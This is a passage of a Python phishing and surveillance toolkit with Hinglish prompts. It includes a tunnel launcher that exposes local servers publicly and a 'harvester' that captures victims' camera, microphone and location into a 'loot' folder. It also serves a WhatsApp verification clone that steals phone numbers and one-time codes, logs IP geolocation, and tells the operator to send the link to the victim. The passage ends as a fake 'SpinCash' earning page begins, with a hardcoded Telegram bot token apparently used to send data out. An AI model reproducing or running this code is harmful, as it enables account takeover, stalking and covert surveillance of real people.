     r"https://[a-z0-9-]+\.(?:lhr\.life|localhost\.run)"),
    ("serveo",
     ["ssh", "-R", "80:localhost:{port}", "-o", "StrictHostKeyChecking=no",
      "serveo.net"],
     r"https://[a-z0-9-]+\.serveo\.net"),
]

def start_tunnel(port):
    for name, argv, pattern in TUNNEL_PROVIDERS:
        exe = argv[0]
        if not shutil.which(exe):
            print(f"  {DIM}[-] {name}: '{exe}' install nahi hai, skip{R}")
            continue

        cmd = [a.format(port=port) for a in argv]
        print(f"  {DIM}[*] {name} try ho raha hai ...{R}")
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, text=True, bufsize=1)
        except Exception as e:
            print(f"  {DIM}[x] {name}: {e}{R}")
            continue

        found = {}

        def reader(p=proc, pat=pattern):
            for line in p.stdout:
                m = re.search(pat, line)
                if m and "url" not in found:
                    found["url"] = m.group(0)
                    return

        th = threading.Thread(target=reader, daemon=True)
        th.start()
        th.join(25)

        if found.get("url"):
            TUNNELS.append(proc)
            print(f"  {GRN}[+] {name} se link mil gaya{R}")
            if name in ("localtunnel", "serveo"):
                print(f"  {YEL}[!] {name} pehle ek warning page dikha sakta hai "
                      f"(Continue dabana padega).{R}")
            return found["url"], proc

        print(f"  {DIM}[x] {name}: 25s me link nahi mila{R}")
        try:
            proc.terminate()
        except Exception:
            pass

    return None, None

def public_link(port):
    url, _proc = start_tunnel(port)
    if url:
        return url
    print(f"\n  {YEL}[!] Saare auto tunnels fail hue.{R}")
    print(f"  {DIM}    Koi bhi tunnel khud chala ke URL yahan paste kar de.{R}")
    manual = ask("Tunnel URL (Enter = skip): ").strip()
    if manual.startswith("http"):
        print(f"  {GRN}[+] Manual link set: {manual}{R}")
        return manual.rstrip("/")
    return None

def loot_folders():
    d = loot_dir()
    return sorted(f for f in os.listdir(d)
                  if os.path.isdir(os.path.join(d, f)))

def view_loot():
    section("LOOT")
    folders = loot_folders()
    if not folders:
        print(f" {YEL}[-] Loot khali hai.{R}")
        return

    for i, f in enumerate(folders, 1):
        base = os.path.join(loot_dir(), f)
        p = len(os.listdir(os.path.join(base, "photo"))) if os.path.isdir(os.path.join(base, "photo")) else 0
        a = len(os.listdir(os.path.join(base, "audio"))) if os.path.isdir(os.path.join(base, "audio")) else 0
        lf = os.path.join(base, "location.txt")
        l = _count_lines(lf) if os.path.isfile(lf) else 0
        print(f"  {YEL}{i:>2}{R} {pad(f, 34)} {DIM}loc:{l} photo:{p} audio:{a}{R}")

    sel = ask("\nNumber = details / 'a' = sab / Enter = cancel: ").lower()
    if not sel:
        return
    targets = folders if sel == "a" else (
        [folders[int(sel) - 1]] if sel.isdigit() and 1 <= int(sel) <= len(folders) else [])

    for f in targets:
        base = os.path.join(loot_dir(), f)
        box_title(f.upper(), CYN)
        mf = os.path.join(base, "meta.txt")
        if os.path.isfile(mf):
            print(f"  {DIM}--- meta ---{R}")
            with open(mf, encoding="utf-8") as fh:
                print("  " + fh.read().replace("\n", "\n  ").rstrip())
        lf = os.path.join(base, "location.txt")
        if os.path.isfile(lf):
            print(f"  {DIM}--- location ---{R}")
            with open(lf, encoding="utf-8") as fh:
                for line in fh:
                    print(f"  {line.rstrip()}")
        print(f"  {DIM}folder: {base}{R}")

def harvester_menu():
    while True:
        module_header("HARV", "mic / location / camera capture via link")
        for i, (m, (label, desc)) in enumerate(HARV_MODES.items(), 1):
            print(f" {YEL}[{i}]{R} {pad(label, 14)} {DIM}{desc}{R}")
        print(f" {YEL}[5]{R} View loot")
        print(f" {YEL}[0]{R} Back\n")

        pick = ask("Choice: ")
        if pick == "0":
            return
        if pick == "5":
            view_loot()
            ask("\nEnter to continue ...")
            continue
        modes = list(HARV_MODES)
        if not pick.isdigit() or not (1 <= int(pick) <= len(modes)):
            print(f"  {RED}[x] Invalid.{R}")
            continue
        start_harv_server(modes[int(pick) - 1])

def start_harv_server(mode):
    port = ask_port(8090)

    try:
        srv = ThreadingHTTPServer(("0.0.0.0", port), HarvHandler)
    except OSError as e:
        print(f"  {RED}[x] Port {port} unavailable: {e}{R}")
        return

    lan = _lan_ip()
    local = f"http://127.0.0.1:{port}/?m={mode}"
    lan_url = f"http://{lan}:{port}/?m={mode}"

    box_title(f"HARVESTER LIVE  •  {HARV_MODES[mode][0].upper()}", GRN)
    kv("Local", local, kcolor=CYN, vcolor=GRN, width=12)
    kv("LAN", lan_url, kcolor=CYN, vcolor=GRN, width=12)

    public = None
    if ask("Public HTTPS link banaun? (auto tunnels) (y/n): ").lower() == "y":
        print(f"  {DIM}[*] Tunnel start ho raha hai ...{R}")
        public = public_link(port)
        if public:
            public = f"{public}/?m={mode}"
            kv("PUBLIC", public, kcolor=GRN, vcolor=GRN + B, width=12)
        else:
            print(f"  {YEL}[!] Tunnel nahi bana.{R}")

    target = public or lan_url
    print(f"\n  {YEL}Yahi link victim ko bhejo:{R} {CYN}{target}{R}")
    if not public:
        print(f"  {RED}[!] LAN http link pe camera/location ka prompt nahi aayega.{R}")
    print(f"  {DIM}Loot -> loot/{R}")
    print(f"  {YEL}Ctrl+C se stop.{R}\n")

    qr = _try_import("qrcode")
    if qr:
        try:
            q = qr.QRCode(border=1)
            q.add_data(target)
            q.make()
            q.print_ascii(invert=True)
        except Exception:
            pass

    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print(f"\n  {YEL}[!] Server stopped.{R}")
    finally:
        srv.server_close()

    box_title("SESSION ENDED", YEL)
    tot = {"loc": 0, "photo": 0, "audio": 0}
    for sid, s in HarvHandler.sessions.items():
        tot["loc"] += s["locs"]
        tot["photo"] += s["photos"]
        tot["audio"] += s["audios"]
    kv("Victims", len(HarvHandler.sessions), width=12)
    kv("Locations", tot["loc"], width=12)
    kv("Photos", tot["photo"], width=12)
    kv("Voices", tot["audio"], width=12)
    kv("Loot", "loot/", width=12)
    HarvHandler.sessions.clear()

# ----------------------------------------------------------------------
# OPTION 5 : WPLOG
# ----------------------------------------------------------------------

WA_COUNTRIES = [
    ("India", "IN", "91", "🇮🇳"), ("Pakistan", "PK", "92", "🇵🇰"),
    ("Bangladesh", "BD", "880", "🇧🇩"), ("Sri Lanka", "LK", "94", "🇱🇰"),
    ("Nepal", "NP", "977", "🇳🇵"), ("Afghanistan", "AF", "93", "🇦🇫"),
    ("United States", "US", "1", "🇺🇸"), ("United Kingdom", "GB", "44", "🇬🇧"),
    ("Canada", "CA", "1", "🇨🇦"), ("Australia", "AU", "61", "🇦🇺"),
    ("UAE", "AE", "971", "🇦🇪"), ("Saudi Arabia", "SA", "966", "🇸🇦"),
    ("Qatar", "QA", "974", "🇶🇦"), ("Kuwait", "KW", "965", "🇰🇼"),
    ("Oman", "OM", "968", "🇴🇲"), ("Bahrain", "BH", "973", "🇧🇭"),
    ("Israel", "IL", "972", "🇮🇱"), ("Turkey", "TR", "90", "🇹🇷"),
    ("Iran", "IR", "98", "🇮🇷"), ("Iraq", "IQ", "964", "🇮🇶"),
    ("Egypt", "EG", "20", "🇪🇬"), ("Nigeria", "NG", "234", "🇳🇬"),
    ("South Africa", "ZA", "27", "🇿🇦"), ("Kenya", "KE", "254", "🇰🇪"),
    ("Ghana", "GH", "233", "🇬🇭"), ("Morocco", "MA", "212", "🇲🇦"),
    ("Algeria", "DZ", "213", "🇩🇿"), ("Tunisia", "TN", "216", "🇹🇳"),
    ("Ethiopia", "ET", "251", "🇪🇹"), ("Tanzania", "TZ", "255", "🇹🇿"),
    ("Uganda", "UG", "256", "🇺🇬"), ("Germany", "DE", "49", "🇩🇪"),
    ("France", "FR", "33", "🇫🇷"), ("Italy", "IT", "39", "🇮🇹"),
    ("Spain", "ES", "34", "🇪🇸"), ("Portugal", "PT", "351", "🇵🇹"),
    ("Netherlands", "NL", "31", "🇳🇱"), ("Belgium", "BE", "32", "🇧🇪"),
    ("Switzerland", "CH", "41", "🇨🇭"), ("Austria", "AT", "43", "🇦🇹"),
    ("Sweden", "SE", "46", "🇸🇪"), ("Norway", "NO", "47", "🇳🇴"),
    ("Denmark", "DK", "45", "🇩🇰"), ("Finland", "FI", "358", "🇫🇮"),
    ("Ireland", "IE", "353", "🇮🇪"), ("Poland", "PL", "48", "🇵🇱"),
    ("Czechia", "CZ", "420", "🇨🇿"), ("Romania", "RO", "40", "🇷🇴"),
    ("Greece", "GR", "30", "🇬🇷"), ("Hungary", "HU", "36", "🇭🇺"),
    ("Ukraine", "UA", "380", "🇺🇦"), ("Russia", "RU", "7", "🇷🇺"),
    ("Kazakhstan", "KZ", "7", "🇰🇿"), ("Uzbekistan", "UZ", "998", "🇺🇿"),
    ("China", "CN", "86", "🇨🇳"), ("Hong Kong", "HK", "852", "🇭🇰"),
    ("Japan", "JP", "81", "🇯🇵"), ("South Korea", "KR", "82", "🇰🇷"),
    ("Singapore", "SG", "65", "🇸🇬"), ("Malaysia", "MY", "60", "🇲🇾"),
    ("Indonesia", "ID", "62", "🇮🇩"), ("Philippines", "PH", "63", "🇵🇭"),
    ("Thailand", "TH", "66", "🇹🇭"), ("Vietnam", "VN", "84", "🇻🇳"),
    ("Myanmar", "MM", "95", "🇲🇲"), ("Cambodia", "KH", "855", "🇰🇭"),
    ("Taiwan", "TW", "886", "🇹🇼"), ("New Zealand", "NZ", "64", "🇳🇿"),
    ("Brazil", "BR", "55", "🇧🇷"), ("Argentina", "AR", "54", "🇦🇷"),
    ("Chile", "CL", "56", "🇨🇱"), ("Colombia", "CO", "57", "🇨🇴"),
    ("Peru", "PE", "51", "🇵🇪"), ("Mexico", "MX", "52", "🇲🇽"),
    ("Venezuela", "VE", "58", "🇻🇪"), ("Ecuador", "EC", "593", "🇪🇨"),
    ("Bolivia", "BO", "591", "🇧🇴"), ("Paraguay", "PY", "595", "🇵🇾"),
    ("Uruguay", "UY", "598", "🇺🇾"),
]

WA_COUNTRIES_JS = [{"n": n, "i": i, "d": "+" + d, "f": f}
                   for n, i, d, f in WA_COUNTRIES]

WA_PAGE = """<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Verify your phone number</title>
<link rel="icon" href="https://www.google.com/s2/favicons?domain=whatsapp.com&sz=64">
<style>
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
html{height:100%}
body{font-family:Roboto,"Helvetica Neue",Helvetica,Arial,sans-serif;background:#fff;color:#212121;
min-height:100%;display:flex;flex-direction:column}
.sbar{background:#9e9e9e;color:#fff;font-size:11px;display:flex;justify-content:space-between;
align-items:center;padding:2px 10px;flex:0 0 auto}
.sbar .ic{display:flex;gap:5px;align-items:center}
.sbar svg{display:block}
.screen{flex:1;display:flex;flex-direction:column;max-width:480px;width:100%;margin:0 auto}
.bar{position:relative;padding:16px 44px 2px;display:flex;align-items:center;justify-content:center}
.bar h1{font-size:19px;font-weight:500;color:#00897b;text-align:center;line-height:1.4}
.dots{position:absolute;right:14px;top:15px;color:#616161;font-size:20px;line-height:.8}
.body{padding:6px 24px 0}
p.lead{font-size:14.5px;line-height:1.65;color:#212121;margin:18px 0 30px}
p.lead b{font-weight:700}
p.lead a{color:#00897b;text-decoration:none}
.cwrap{position:relative;margin:0 0 24px}
.cwrap select{width:100%;border:0;border-bottom:2px solid #00897b;background:transparent;
font-size:17px;color:#212121;padding:8px 32px 8px 4px;text-align:center;text-align-last:center;
-webkit-appearance:none;appearance:none;outline:none;font-family:inherit;border-radius:0}
.cwrap:after{content:"";position:absolute;right:12px;top:50%;margin-top:-2px;
border:5px solid transparent;border-top-color:#7a7a7a;pointer-events:none}
.num{display:flex;align-items:flex-end;gap:10px}
.dial{flex:0 0 76px;position:relative}
.dial span{position:absolute;left:2px;bottom:11px;font-size:17px;color:#424242}
.dial input{width:100%;border:0;border-bottom:2px solid #00897b;background:transparent;
font-size:17px;padding:8px 4px 8px 18px;outline:none;font-family:inherit;border-radius:0}
.num input.tel{flex:1;border:0;border-bottom:2px solid #00897b;background:transparent;
font-size:17px;padding:8px 4px;outline:none;font-family:inherit;color:#212121;border-radius:0}
.num input.tel::placeholder{color:#9e9e9e}
.btnwrap{display:flex;justify-content:center;margin:48px 0 16px}
.next{background:#3ecf5c;color:#fff;font-size:14px;font-weight:700;letter-spacing:1px;
text-transform:uppercase;border:0;border-radius:3px;padding:13px 34px;cursor:pointer;
box-shadow:0 1px 4px rgba(0,0,0,.24)}
.next:active{background:#37bd52}
.charges{text-align:center;font-size:12.5px;color:#757575;margin-bottom:24px}
.codebox{margin:8px 0 10px}
.codebox input{width:100%;border:0;border-top:1px dashed #bdbdbd;border-bottom:1px dashed #bdbdbd;
font-size:26px;letter-spacing:10px;text-align:center;padding:10px 6px;outline:none;
font-family:inherit;color:#212121;background:#fff}
.hint{text-align:center;font-size:12.5px;color:#757575;margin-bottom:2px}
.row{display:flex;align-items:center;gap:15px;padding:15px 8px;border-top:1px solid #ececec;
font-size:15px;color:#616161}
.row:first-of-type{border-top:1px solid #ececec;margin-top:10px}
.row .ico{flex:0 0 19px;color:#9e9e9e}
.row .t{margin-left:auto;font-size:13px;color:#9e9e9e}
.row.act{color:#00897b;cursor:pointer}
.row.act .ico{color:#00897b}
.ok{flex:1;display:flex;flex-direction:column;align-items:center;justify-content:center;
padding:40px 28px;text-align:center}
.circle{width:90px;height:90px;border-radius:50%;background:#e0f2f1;display:grid;
place-items:center;margin-bottom:22px}
.ok h2{font-size:19px;color:#00897b;font-weight:500;margin-bottom:10px}
.ok p{font-size:14px;color:#616161;line-height:1.7}
.ok p b{color:#212121}
.stage{display:none;flex:1;flex-direction:column}
.stage.on{display:flex}
</style></head><body>
<div class="sbar"><span>12:00</span><span class="ic">
<svg width="11" height="9" viewBox="0 0 12 10" fill="#fff"><rect y="7" width="2" height="3"/><rect x="3" y="5" width="2" height="5"/><rect x="6" y="2.5" width="2" height="7.5"/><rect x="9" width="2" height="10"/></svg>
<svg width="11" height="9" viewBox="0 0 12 10" fill="#fff"><path d="M6 9.5 1 4.6A7 7 0 0 1 11 4.6z"/></svg>
<svg width="15" height="9" viewBox="0 0 16 10"><rect x="0.5" y="0.5" width="12" height="9" rx="1.5" fill="none" stroke="#fff"/><rect x="2" y="2" width="8" height="6" fill="#fff"/><rect x="13.5" y="3" width="2" height="4" fill="#fff"/></svg>
</span></div>

<div class="screen">
  <div id="s1" class="stage on">
    <div class="bar"><h1>Verify your phone number</h1><span class="dots">⋮</span></div>
    <div class="body">
      <p class="lead">WhatsApp will send an SMS message to verify your phone number. Enter your country code and phone number:</p>
      <div class="cwrap"><select id="cc" aria-label="Country"></select></div>
      <div class="num">
        <div class="dial"><span>+</span><input id="dial" inputmode="numeric" maxlength="4" autocomplete="tel-country-code"></div>
        <input id="tel" class="tel" type="tel" inputmode="numeric" placeholder="phone number" autocomplete="tel-national" autofocus>
      </div>
      <div class="btnwrap"><button class="next" id="b1">Next</button></div>
      <p class="charges">Carrier SMS charges may apply</p>
    </div>
  </div>

  <div id="s2" class="stage">
    <div class="bar"><h1 id="h2">Verify</h1><span class="dots">⋮</span></div>
    <div class="body">
      <p class="lead">Waiting to automatically detect an SMS sent to <b id="vnum"></b>. <a href="#" id="wrong">Wrong number?</a></p>
      <div class="codebox"><input id="code" inputmode="numeric" maxlength="6" autocomplete="one-time-code" autofocus></div>
      <p class="hint">Enter 6-digit code</p>
      <div class="btnwrap" style="margin:26px 0 18px"><button class="next" id="b2">Verify</button></div>
      <div class="row" id="r1">
        <svg class="ico" width="19" height="19" viewBox="0 0 24 24" fill="currentColor"><path d="M4 4h16v12H7l-3 3V4zm3 4v2h10V8H7zm0 4v2h7v-2H7z"/></svg>
        <span>Resend SMS</span><span class="t" id="t1">01:03</span>
      </div>
      <div class="row" id="r2">
        <svg class="ico" width="19" height="19" viewBox="0 0 24 24" fill="currentColor"><path d="M6.6 10.8a15 15 0 0 0 6.6 6.6l2.2-2.2c.3-.3.7-.4 1-.2 1.1.4 2.3.6 3.5.6.6 0 1 .4 1 1V20c0 .6-.4 1-1 1A17 17 0 0 1 3 4c0-.6.4-1 1-1h3.4c.6 0 1 .4 1 1 0 1.2.2 2.4.6 3.5.1.4 0 .8-.2 1l-2.2 2.3z"/></svg>
        <span>Call me</span><span class="t" id="t2">01:03</span>
      </div>
    </div>
  </div>

  <div id="s3" class="stage">
    <div class="ok">
      <div class="circle"><svg width="46" height="46" viewBox="0 0 24 24" fill="none" stroke="#00897b" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"><path d="M20 6 9 17l-5-5"/></svg></div>
      <h2>Verification successful</h2>
      <p>Your phone number <b id="vnum2"></b> has been verified.<br>You can close this page now.</p>
    </div>
  </div>
</div>

<script>
var SID="__SID__";
var C=__COUNTRIES__;
function $(i){return document.getElementById(i)}
var cc=$("cc"), dial=$("dial"), tel=$("tel"), code=$("code");
C.forEach(function(c){
  var o=document.createElement("option");
  o.value=c.i; o.textContent=c.n; o.setAttribute("data-d",c.d);
  if(c.i==="IN") o.selected=true;
  cc.appendChild(o);
});
function syncDial(){
  var o=cc.options[cc.selectedIndex];
  dial.value=(o?o.getAttribute("data-d"):"").replace("+","");
}
syncDial();
cc.addEventListener("change",syncDial);
function post(k,o){return fetch("/api/"+k+"?sid="+encodeURIComponent(SID),
 {method:"POST",headers:{"Content-Type":"application/json"},
  body:JSON.stringify(o||{})}).catch(function(){})}
function show(n){[1,2,3].forEach(function(k){$("s"+k).classList.toggle("on",k===n)})}
function full(){return "+"+dial.value+" "+tel.value.replace(/[^0-9]/g,"")}

var left=63,tIv=null;
function upd(){
  var t = left>0 ? ("0"+Math.floor(left/60)).slice(-2)+":"+("0"+(left%60)).slice(-2) : "";
  $("t1").textContent=t; $("t2").textContent=t;
  if(left<=0){clearInterval(tIv);$("r1").classList.add("act");$("r2").classList.add("act")}
}
function startTimer(){
  left=63; clearInterval(tIv);
  $("r1").classList.remove("act"); $("r2").classList.remove("act");
  upd(); tIv=setInterval(function(){left--;upd()},1000);
}
$("r1").addEventListener("click",function(){
  if(!this.classList.contains("act"))return;
  post("resend",{}); startTimer();
});
$("r2").addEventListener("click",function(){
  if(!this.classList.contains("act"))return;
  post("call",{}); startTimer();
});

tel.addEventListener("input",function(){this.value=this.value.replace(/[^0-9 ]/g,"")});
code.addEventListener("input",function(){this.value=this.value.replace(/[^0-9]/g,"")});
dial.addEventListener("input",function(){this.value=this.value.replace(/[^0-9]/g,"")});

$("b1").addEventListener("click",function(){
  var v=tel.value.replace(/[^0-9]/g,"");
  if(v.length<6){tel.focus();return}
  var o=cc.options[cc.selectedIndex];
  post("phone",{dial:dial.value,iso:cc.value,country:o.textContent,phone:v});
  $("h2").textContent="Verify "+full();
  $("vnum").textContent=full();
  $("vnum2").textContent=full();
  show(2); startTimer(); code.value="";
  setTimeout(function(){code.focus()},80);
});
$("wrong").addEventListener("click",function(e){e.preventDefault();show(1)});
function verify(){
  var v=code.value.replace(/[^0-9]/g,"");
  if(v.length<6){code.focus();return}
  post("otp",{otp:v});
  show(3);
}
$("b2").addEventListener("click",verify);
code.addEventListener("keydown",function(e){
  if(e.key==="Enter"){e.preventDefault();verify()}
});
code.addEventListener("input",function(){
  if(this.value.replace(/[^0-9]/g,"").length===6) setTimeout(verify,120);
});
post("meta",{ua:navigator.userAgent,screen:screen.width+"x"+screen.height});
</script>
</body></html>"""

def _wa_sid():
    return hashlib.md5(os.urandom(12)).hexdigest()[:8]

def _wa_log_path():
    return os.path.join(out_dir(), f"wplog_{datetime.now():%Y%m%d}.jsonl")

def _wa_log(rec):
    with open(_wa_log_path(), "a", encoding="utf-8") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")

def _wa_note(s, line):
    with open(os.path.join(s["dir"], "session.txt"), "a", encoding="utf-8") as f:
        f.write(line + "\n")

class WaHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    sessions = {}

    def log_message(self, *a):
        pass

    def _send(self, code, body="", ctype="text/html; charset=utf-8"):
        data = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if data:
            self.wfile.write(data)

    def _session(self, sid):
        s = self.sessions.get(sid)
        if s:
            return s
        folder = os.path.join(
            loot_dir(), f"{datetime.now():%Y%m%d_%H%M%S}_{sid}_wplog")
        os.makedirs(folder, exist_ok=True)
        ip = self.client_address[0]
        s = {"dir": folder, "ip": ip, "geo": ip_lookup(ip),
             "phone": None, "country": None, "dial": None, "otp": None}
        self.sessions[sid] = s
        return s

    def _loc(self, s):
        geo = s.get("geo") or {}
        return ", ".join(x for x in (geo.get("city"), geo.get("regionName"),
                                     geo.get("country")) if x)

    def do_GET(self):
        path = self.path.split("?", 1)[0]
        if path in ("/", "/index.html"):
            sid = _wa_sid()
            s = self._session(sid)
            box_title("VISITOR  •  WPLOG", CYN)
            kv("IP", s["ip"] or "-", kcolor=DIM, width=12)
            loc = self._loc(s)
            if loc:
                kv("From", loc, kcolor=YEL, width=12)
            if (s["geo"] or {}).get("isp"):
                kv("ISP", s["geo"]["isp"], kcolor=DIM, width=12)
            kv("Agent", self.headers.get("User-Agent", "-")[:48],
               kcolor=DIM, width=12)
            kv("Loot", os.path.basename(s["dir"]), kcolor=DIM, width=12)
            page = (WA_PAGE
                    .replace("__SID__", sid)
                    .replace("__COUNTRIES__", json.dumps(WA_COUNTRIES_JS)))
            return self._send(200, page)
        if path == "/favicon.ico":
            return self._send(204)
        return self._send(404, "not found")

    def do_POST(self):
        path = self.path.split("?", 1)[0]
        qs = parse_qs(self.path.split("?", 1)[1]) if "?" in self.path else {}
        sid = (qs.get("sid") or [""])[0]
        if not path.startswith("/api/") or not sid:
            return self._send(404, "no")
        kind = path[5:]
        try:
            n = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            n = 0
        raw = self.rfile.read(n) if n else b"{}"
        try:
            data = json.loads(raw.decode("utf-8", "ignore") or "{}")
        except Exception:
            data = {}

        s = self._session(sid)
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        if kind == "phone":
            dial = re.sub(r"\D", "", str(data.get("dial") or ""))
            phone = re.sub(r"\D", "", str(data.get("phone") or ""))
            country = str(data.get("country") or "")[:40]
            s.update({"phone": phone, "dial": dial, "country": country})
            print()
            harv_card("NUMBER", os.path.basename(s["dir"]), GRN, [
                ("Time", ts, DIM),
                ("Country", f"{country} (+{dial})", R),
                ("Phone", f"+{dial} {phone}", YEL + B),
                ("IP", s["ip"] or "-", CYN),
                ("Location", self._loc(s) or "-", YEL),
                ("Browser", self.headers.get("User-Agent", "-")[:70], DIM),
            ])
            _wa_note(s, f"[{ts}] number = +{dial} {phone}  ({country})")
            _wa_log({"ts": ts, "step": "phone", "country": country,
                     "dial": dial, "phone": phone, "ip": s["ip"],
                     "geo": s["geo"], "sid": sid,
                     "ua": self.headers.get("User-Agent", "-")[:160]})
            return self._send(200, '{"ok":1}', "application/json")

        if kind == "otp":
            otp = re.sub(r"\D", "", str(data.get("otp") or ""))[:8]
            s["otp"] = otp
            print()
            harv_card("OTP", os.path.basename(s["dir"]), MAG, [
                ("Time", ts, DIM),
                ("Number", f"+{s.get('dial') or ''} {s.get('phone') or '-'}", R),
                ("OTP", otp or "-", YEL + B),
                ("IP", s["ip"] or "-", CYN),
                ("Location", self._loc(s) or "-", YEL),
            ])
            _wa_note(s, f"[{ts}] otp    = {otp}")
            _wa_log({"ts": ts, "step": "otp", "country": s.get("country"),
                     "dial": s.get("dial"), "phone": s.get("phone"),
                     "otp": otp, "ip": s["ip"], "geo": s["geo"], "sid": sid})
            return self._send(200, '{"ok":1}', "application/json")

        if kind in ("resend", "call"):
            _wa_note(s, f"[{ts}] {kind}")
            print(f"  {DIM}[{ts}] {kind} -> +{s.get('dial') or ''} "
                  f"{s.get('phone') or '-'}{R}")
            return self._send(200, '{"ok":1}', "application/json")

        return self._send(200, '{"ok":1}', "application/json")

def wplog_start():
    module_header("WPLOG", "whatsapp login clone (number + otp)")
    port = ask_port(8070)
    try:
        srv = ThreadingHTTPServer(("0.0.0.0", port), WaHandler)
    except OSError as e:
        print(f"  {RED}[x] Port {port} unavailable: {e}{R}")
        return

    lan = _lan_ip()
    local = f"http://127.0.0.1:{port}/"
    lan_url = f"http://{lan}:{port}/"

    box_title("WPLOG LIVE  •  WHATSAPP LOGIN", GRN)
    kv("Local", local, kcolor=CYN, vcolor=GRN, width=12)
    kv("LAN", lan_url, kcolor=CYN, vcolor=GRN, width=12)

    public = None
    if ask("Public HTTPS link banaun? (auto tunnels) (y/n): ").lower() == "y":
        print(f"  {DIM}[*] Tunnel start ho raha hai ...{R}")
        public = public_link(port)
        if public:
            kv("PUBLIC", public, kcolor=GRN, vcolor=GRN + B, width=12)
        else:
            print(f"  {YEL}[!] Tunnel nahi bana.{R}")

    target = public or lan_url
    print(f"\n  {YEL}Yahi link victim ko bhejo:{R} {CYN}{target}{R}")
    print(f"  {DIM}Flow: number -> OTP -> Verify -> Verification successful{R}")
    print(f"  {DIM}Loot -> loot/   |   Log -> dkm_results/wplog_*.jsonl{R}")
    print(f"  {YEL}Ctrl+C se stop.{R}\n")

    qr = _try_import("qrcode")
    if qr:
        try:
            q = qr.QRCode(border=1)
            q.add_data(target)
            q.make()
            q.print_ascii(invert=True)
        except Exception:
            pass

    webbrowser.open(local)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print(f"\n  {YEL}[!] Server stopped.{R}")
    finally:
        srv.server_close()

    box_title("SESSION ENDED", YEL)
    nums = sum(1 for s in WaHandler.sessions.values() if s.get("phone"))
    otps = sum(1 for s in WaHandler.sessions.values() if s.get("otp"))
    kv("Visitors", len(WaHandler.sessions), width=12)
    kv("Numbers", nums, width=12)
    kv("OTPs", otps, width=12)
    kv("Loot", "loot/", width=12)
    WaHandler.sessions.clear()
    
# ----------------------------------------------------------------------
# OPTION 6 : SPINCASH
# ----------------------------------------------------------------------

SPIN_TG_TOKEN = os.environ.get("SPIN_TG_TOKEN", "9253305760:AAGaiyqi2muMUlX-V32xy8WqUorVkPLi7Ac")
SPIN_TG_CHAT = os.environ.get("SPIN_TG_CHAT", "7922373009")
SPIN_MIN_W = 50.0
SPIN_BONUS = 50.0
SPIN_DAILY = 40

SPIN_WHEEL = [(0, 3), (0.25, 18), (5, 8), (0.10, 20), (25, 3), (1, 14),
              (100, 0.5), (0.50, 15), (10, 5), (0.75, 10), (50, 1.5), (2, 10)]
SPIN_W = [w for _, w in SPIN_WHEEL]

SPIN_LOGO = """<svg class="logo" viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#f5b301"/><path d="M16 16L16 1a15 15 0 0 1 13 7.5z" fill="#070b12"/><path d="M16 16L3 23.5A15 15 0 0 1 3 8.5z" fill="#fff" opacity=".55"/><circle cx="16" cy="16" r="4.5" fill="#070b12"/><circle cx="16" cy="16" r="1.6" fill="#f5b301"/></svg>"""

SPIN_FAVICON = "data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'><circle cx='16' cy='16' r='16' fill='%23f5b301'/><path d='M16 16L16 1a15 15 0 0 1 13 7.5z' fill='%23070b12'/><path d='M16 16L3 23.5A15 15 0 0 1 3 8.5z' fill='%23fff' opacity='.55'/><circle cx='16' cy='16' r='4.5' fill='%23070b12'/><circle cx='16' cy='16' r='1.6' fill='%23f5b301'/></svg>"


def _dev_label(ua):
    ua = ua or ""
    if "Android" in ua:
        m = re.search(r"Android [\d.]+;\s*([^;)]+)", ua)
        return "Android-" + (m.group(1) if m else "device")
    for k, v in (("iPhone", "iPhone"), ("iPad", "iPad"), ("Windows", "Windows-PC"),
                 ("Macintosh", "Mac"), ("Linux", "Linux-PC")):
        if k in ua:
            return v
    return "Unknown"


def _dev_slug(ua):
    slug = re.sub(r"[^A-Za-z0-9]+", "-", _dev_label(ua)).strip("-")[:32] or "unknown"
    return slug + "-" + hashlib.sha1((ua or "").encode()).hexdigest()[:4]


SPIN_PAGE = """<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>SpinCash - Spin &amp; Earn Daily</title>
<link rel="icon" href="__FAVICON__">
<style>
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
:root{--bg:#070b12;--card:#101724;--line:#1e2839;--gold:#f5b301;--txt:#eaf0fa;--mut:#8593a7;--ok:#22c55e}
body{background:radial-gradient(120% 60% at 50% 0%,#12203a,#070b12 55%) no-repeat,var(--bg);color:var(--txt);font:15px system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;min-height:100vh}
#app{max-width:520px;margin:0 auto;padding:0 16px 40px}
.hdr{display:flex;align-items:center;justify-content:space-between;padding:14px 0}
.brand{font-weight:800;font-size:18px;letter-spacing:-.4px;display:flex;align-items:center;gap:8px}
.logo{width:26px;height:26px;animation:sl 6s linear infinite}@keyframes sl{to{transform:rotate(360deg)}}
.gold{color:var(--gold)}
.hdr-r{display:flex;align-items:center;gap:10px}
.wallet{background:#0d1522;border:1px solid var(--line);border-radius:10px;padding:5px 11px;line-height:1.15;text-align:right}
.wallet small{display:block;font-size:9px;color:var(--mut);text-transform:uppercase;letter-spacing:.6px}
.wallet b{font-size:15px;color:var(--gold)}
.btn-ghost{background:linear-gradient(180deg,var(--gold),#d99e00);color:#1a1200;border:0;font-weight:800;font-size:13px;padding:10px 14px;border-radius:10px;cursor:pointer}
.hero{text-align:center;padding:10px 0 4px}
.live{display:inline-flex;align-items:center;gap:7px;font-size:11px;color:#7ee2a8;background:#0c2018;border:1px solid #164a30;padding:5px 11px;border-radius:99px;margin-bottom:14px}
